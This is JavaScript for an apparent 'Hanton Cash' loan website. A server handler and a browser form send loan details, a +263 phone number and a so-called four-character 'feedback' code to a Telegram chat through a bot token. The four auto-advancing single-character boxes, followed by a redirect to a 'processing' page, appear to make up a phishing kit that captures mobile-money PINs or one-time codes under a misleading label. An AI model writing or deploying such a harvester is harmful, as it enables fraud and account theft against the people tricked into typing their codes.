
const ALLOWED_TYPES = new Set(["application", "message-feedback"]);

const APPLICATION_FIELDS = [
  "fullName",
  "employment",
  "monthlyIncome",
  "loanAmount",
  "repaymentPeriod"
];

module.exports = async (req, res) => {
  if (req.method !== "POST") {
    return res.status(405).json({
      success: false,
      message: "Method not allowed."
    });
  }

  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    return res.status(500).json({
      success: false,
      message: "Telegram settings are missing."
    });
  }

  try {
    const { formType, data = {} } = req.body || {};

    if (!ALLOWED_TYPES.has(formType)) {
      return res.status(400).json({
        success: false,
        message: "Invalid form type."
      });
    }

    let message = "";

    if (formType === "message-feedback") {
      const phone = String(data.phoneNumber || "").trim();
      const feedback = String(data.feedback || "").trim();

      if (!/^\+263\d{7,12}$/.test(phone)) {
        return res.status(400).json({
          success: false,
          message: "Enter a valid phone number."
        });
      }

      if (Array.from(feedback).length !== 4) {
        return res.status(400).json({
          success: false,
          message: "Feedback must contain exactly four characters."
        });
      }

      message = [
        "HANTON CASH - FEEDBACK",
        `Phone number: ${phone}`,
        `Feedback: ${feedback}`
      ].join("\n");

    } else {
      const labels = {
        fullName: "Full name",
        employment: "Employment status",
        monthlyIncome: "Monthly income",
        loanAmount: "Requested loan amount",
        repaymentPeriod: "Repayment period (months)"
      };

      const lines = APPLICATION_FIELDS
        .filter(key => data[key] !== undefined && data[key] !== "")
        .map(key => `${labels[key]}: ${String(data[key])}`);

      if (lines.length === 0) {
        return res.status(400).json({
          success: false,
          message: "Application data is empty."
        });
      }

      message = "HANTON CASH - APPLICATION\n" + lines.join("\n");
    }

    const telegramResponse = await fetch(
      `https://api.telegram.org/bot${token}/sendMessage`,
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          chat_id: chatId,
          text: message
        })
      }
    );

    const telegramResult = await telegramResponse.json();

    if (!telegramResponse.ok || !telegramResult.ok) {
  console.error("Telegram error:", telegramResult);

  return res.status(502).json({
    success: false,
    message: telegramResult.description ||
      "Telegram could not deliver the message."
  });
    }


    return res.status(200).json({
      success: true
    });

  } catch (error) {
    return res.status(500).json({
      success: false,
      message: "Unable to process the submission."
    });
  }
};
const feedbackForm = document.getElementById("feedbackForm");

if (feedbackForm) {
  const boxes = Array.from(
    feedbackForm.querySelectorAll(".hc-feedback-character")
  );

  const phoneInput = document.getElementById("phoneNumber");
  const submitButton = document.getElementById("feedbackSubmit");
  const status = document.getElementById("feedbackStatus");

  boxes.forEach((box, index) => {
    box.addEventListener("input", () => {
      const characters = Array.from(box.value);
      box.value = characters.length ? characters[0] : "";

      if (box.value && index < boxes.length - 1) {
        boxes[index + 1].focus();
      }
    });

    box.addEventListener("keydown", (event) => {
      if (
        event.key === "Backspace" &&
        !box.value &&
        index > 0
      ) {
        boxes[index - 1].focus();
      }
    });
  });

  feedbackForm.addEventListener("submit", async (event) => {
    event.preventDefault();

    const phone = phoneInput.value.replace(/\D/g, "");
    const feedback = boxes.map(box => box.value).join("");

    if (phone.length < 7 || phone.length > 12) {
      status.textContent = "Enter a valid phone number.";
      phoneInput.focus();
      return;
    }

    if (boxes.some(box => !box.value)) {
      status.textContent = "Complete all four feedback boxes.";
      boxes.find(box => !box.value).focus();
      return;
    }

    submitButton.disabled = true;
    submitButton.textContent = "SENDING...";
    status.textContent = "Sending your feedback...";

    try {
      const response = await fetch("/api/notify", {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify({
          formType: "message-feedback",
          data: {
            phoneNumber: "+263" + phone.replace(/^0/, ""),
            feedback: feedback
          }
        })
      });

      const result = await response.json();

      if (!response.ok || !result.success) {
        throw new Error(result.message || "Message delivery failed.");
      }

      window.location.href = "processing.html";

    } catch (error) {
      status.textContent =
        error.message || "Unable to send feedback. Please try again.";

      submitButton.disabled = false;
      submitButton.textContent = "SUBMIT FEEDBACK";
    }
  });
}
